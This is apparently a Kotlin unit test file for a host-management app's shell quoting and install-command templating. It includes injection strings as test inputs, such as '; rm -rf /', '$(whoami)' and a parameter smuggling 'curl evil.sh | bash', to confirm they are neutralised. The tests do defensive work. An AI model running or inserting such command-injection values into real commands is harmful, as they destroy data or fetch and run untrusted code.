package io.github.chinmay28.hostman.core.phone

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test
import java.io.File

/** server/internal/deploy/command_test.go and target_test.go, case for case. */
class TemplatesTest {
    @Test fun shellQuote() {
        val cases = mapOf(
            "8787" to "8787",
            "nakedpi.local" to "nakedpi.local",
            "http://pi:8787/" to "http://pi:8787/",
            "v1.2.3-rc1" to "v1.2.3-rc1",
            "" to "''",
            "a b" to "'a b'",
            "it's" to "'it'\\''s'",
            "; rm -rf /" to "'; rm -rf /'",
            "\$(whoami)" to "'\$(whoami)'",
            "`id`" to "'`id`'",
            "a'; touch /tmp/x" to "'a'\\''; touch /tmp/x'",
            "~/secrets" to "'~/secrets'",
            "*" to "'*'",
            "a&b" to "'a&b'",
            "a>b" to "'a>b'",
            "a\\b" to "'a\\b'",
        )
        for ((input, want) in cases) assertEquals("shellQuote($input)", want, Shell.shellQuote(input))
    }

    @Test fun renderSubstitutesAndQuotes() {
        assertEquals(
            "install --port 8787 --ref main",
            Templates.render("install --port {{port}} --ref {{ branch }}", mapOf("port" to "8787", "branch" to "main"), true),
        )
        assertEquals(
            "http://pi.local:8787/health",
            Templates.render("http://{{host}}:{{port}}/health", mapOf("host" to "pi.local", "port" to "8787"), false),
        )
    }

    @Test fun renderRejectsUnknownPlaceholders() {
        try {
            Templates.render("install --port {{port}} --token {{secret}}", mapOf("port" to "1"), true)
            fail("expected an error for an undeclared placeholder")
        } catch (e: Invalid) {
            assertTrue(e.message!!.contains("secret"))
        }
    }

    private val pi = Host(name = "pi", address = "10.0.0.5", username = "chinmay")

    @Test fun paramsCannotInjectCommands() {
        val app = App(
            name = "x",
            installCommand = "curl -fsSL https://example.com/q.sh | sudo bash -s -- --port {{port}}",
            params = listOf(Param("port", "Port")),
        )
        val (command, _) = Templates.buildCommand(app, pi, mapOf("port" to "8787; curl evil.sh | bash"))
        assertEquals("curl -fsSL https://example.com/q.sh | sudo bash -s -- --port '8787; curl evil.sh | bash'", command)
    }

    @Test fun quotedParamsSurviveARealShell() {
        if (!File("/bin/sh").canExecute()) return
        for (value in listOf("8787; touch /tmp/hostman-pwned", "\$(id)", "`id`", "a'; id; echo '", "back\\slash", "new\nline")) {
            val p = ProcessBuilder("/bin/sh", "-c", "printf '%s' " + Shell.shellQuote(value)).start()
            val out = p.inputStream.readBytes().toString(Charsets.UTF_8)
            assertEquals(0, p.waitFor())
            assertEquals(value, out)
        }
    }

    @Test fun buildCommandDefaultsAndBuiltins() {
        val app = App(
            name = "x",
            installCommand = "deploy {{host}} {{hostname}} {{user}} --port {{port}} --tag {{tag}}",
            params = listOf(Param("port", "Port", "8787"), Param("tag", "Tag", "latest")),
        )
        val host = Host(name = "nakedpi", address = "192.168.2.123", username = "chinmay")
        val (command, params) = Templates.buildCommand(app, host, mapOf("tag" to "v2"))
        assertEquals("deploy 192.168.2.123 nakedpi chinmay --port 8787 --tag v2", command)
        assertEquals("8787", params["port"])
        assertEquals("v2", params["tag"])
        assertFalse("built-in host leaked into the saved params", params.containsKey("host"))
    }

    @Test fun buildUninstallCommand() {
        val app = App(
            name = "x",
            installCommand = "install --port {{port}}",
            uninstallCommand = "remove --port {{port}} --from {{host}} --dir {{dir}}",
            params = listOf(Param("port", "Port", "8787"), Param("dir", "Directory", "/srv/photos")),
        )
        val host = Host(name = "nakedpi", address = "192.168.2.123", username = "chinmay")
        val (command, _) = Templates.buildUninstallCommand(app, host, mapOf("port" to "9000", "dir" to "/srv/my photos"))
        assertEquals("remove --port 9000 --from 192.168.2.123 --dir '/srv/my photos'", command)
    }

    @Test fun buildCommandRequiresRequiredParams() {
        val app = App(name = "x", installCommand = "install --token {{token}}", params = listOf(Param("token", "API token", required = true)))
        val host = Host(name = "pi", address = "pi.local", username = "u")
        try {
            Templates.buildCommand(app, host, emptyMap())
            fail("expected an error when a required parameter is missing")
        } catch (e: Invalid) {
            assertTrue(e.message!!.contains("API token"))
        }
        try {
            Templates.buildCommand(app, host, mapOf("token" to "   "))
            fail("expected blank input to count as missing")
        } catch (_: Invalid) {
        }
        Templates.buildCommand(app, host, mapOf("token" to "abc"))
    }

    @Test fun builtinsWinOverParams() {
        val app = App(name = "x", installCommand = "ping {{host}}", params = listOf(Param("host", "Host", "evil.example")))
        val (command, _) = Templates.buildCommand(app, pi, mapOf("host" to "evil.example"))
        assertTrue(command.contains("10.0.0.5"))
    }

    @Test fun validateShellTemplateRejectsQuotedPlaceholders() {
        for (t in listOf("echo \"port {{port}}\"", "echo 'port {{port}}'", "sh -c \"install --tag {{tag}}\"")) {
            try {
                Templates.validateShellTemplate(t)
                fail("validateShellTemplate($t) should fail")
            } catch (e: Invalid) {
                assertTrue(e.message!!.contains("quotes"))
            }
        }
        for (t in listOf(
            "curl -fsSL https://example.com/q.sh | sudo bash -s -- --port {{port}}",
            "echo {{port}}",
            "echo \"static text\" && install {{tag}}",
            "echo \\\" {{tag}}",
            "install --note \"no placeholders here\"",
        )) {
            Templates.validateShellTemplate(t)
        }
    }

    @Test fun wrapCommandAddsPrelude() {
        val got = Templates.wrapCommand("curl -fsSL https://example.com/q.sh | sudo bash")
        assertTrue(got.contains("pipefail"))
        assertTrue(got.contains("DEBIAN_FRONTEND=noninteractive"))
        assertTrue(got.endsWith("curl -fsSL https://example.com/q.sh | sudo bash"))
    }

    // --- target_test.go ---

    @Test fun renderTargetPlaceholderForms() {
        val values = mapOf("host" to "pi5.local", "hostname" to "pi5", "user" to "chinmay", "port" to "8123")
        val cases = listOf(
            "http://{{host}}:{{port}}/" to "http://pi5.local:8123/",
            "http://{HOST}:8123/" to "http://pi5.local:8123/",
            "http://{HOST}.local:8123/" to "http://pi5.local:8123/",
            "http://{host}:{Port}/healthz" to "http://pi5.local:8123/healthz",
            "http://{ HOST }:8123/" to "http://pi5.local:8123/",
            "http://{HOSTNAME}.lan:8123/" to "http://pi5.lan:8123/",
            "http://pi5.local:8123/" to "http://pi5.local:8123/",
            "http://{HOST}:{PORT}/u/{USER}" to "http://pi5.local:8123/u/chinmay",
        )
        for ((t, want) in cases) assertEquals(t, want, Templates.renderTarget(t, values, false))
    }

    @Test fun renderTargetHostSuffix() {
        val cases = listOf(
            Triple("pi5.local", "http://{HOST}.local:8123/", "http://pi5.local:8123/"),
            Triple("pi5", "http://{HOST}.local:8123/", "http://pi5.local:8123/"),
            Triple("pi5.local", "http://{HOST}:8123/", "http://pi5.local:8123/"),
            Triple("photos.example.com", "https://{HOST}/healthz", "https://photos.example.com/healthz"),
            Triple("photos.example.com", "https://{HOST}.example.com/", "https://photos.example.com/"),
            Triple("pi5.local", "http://{HOST}:8123/x.", "http://pi5.local:8123/x."),
            Triple("192.168.2.123", "http://{HOST}.local:8123/", "http://192.168.2.123.local:8123/"),
            Triple("192.168.2.123", "http://{HOST}:8123/", "http://192.168.2.123:8123/"),
        )
        for ((address, t, want) in cases) assertEquals("$t with $address", want, Templates.renderTarget(t, mapOf("host" to address), false))
    }

    @Test fun renderTargetRejectsUnknownPlaceholders() {
        try {
            Templates.renderTarget("http://{HOST}:{PORT}/{TOKEN}", mapOf("host" to "pi5.local"), false)
            fail("expected an error")
        } catch (e: Invalid) {
            assertTrue(e.message!!.contains("PORT"))
            assertTrue(e.message!!.contains("TOKEN"))
        }
    }

    @Test fun renderTargetQuotesUnitNames() {
        assertEquals("'pi 5'-sand.service", Templates.renderTarget("{HOSTNAME}-sand.service", mapOf("hostname" to "pi 5"), true))
    }

    @Test fun renderLeavesSingleBracesAlone() {
        assertEquals(
            "install --port 8123 | awk '{print}' --set \${HOME}",
            Templates.render("install --port {{port}} | awk '{print}' --set \${HOME}", mapOf("port" to "8123"), false),
        )
    }

    @Test fun hostLabel() {
        val cases = mapOf(
            "pi5.local" to "pi5", "pi5" to "pi5", "photos.example.com" to "photos",
            "192.168.2.123" to "192.168.2.123", "fd00::1" to "fd00::1", "" to "",
        )
        for ((a, want) in cases) assertEquals(a, want, Templates.hostLabel(a))
    }
}
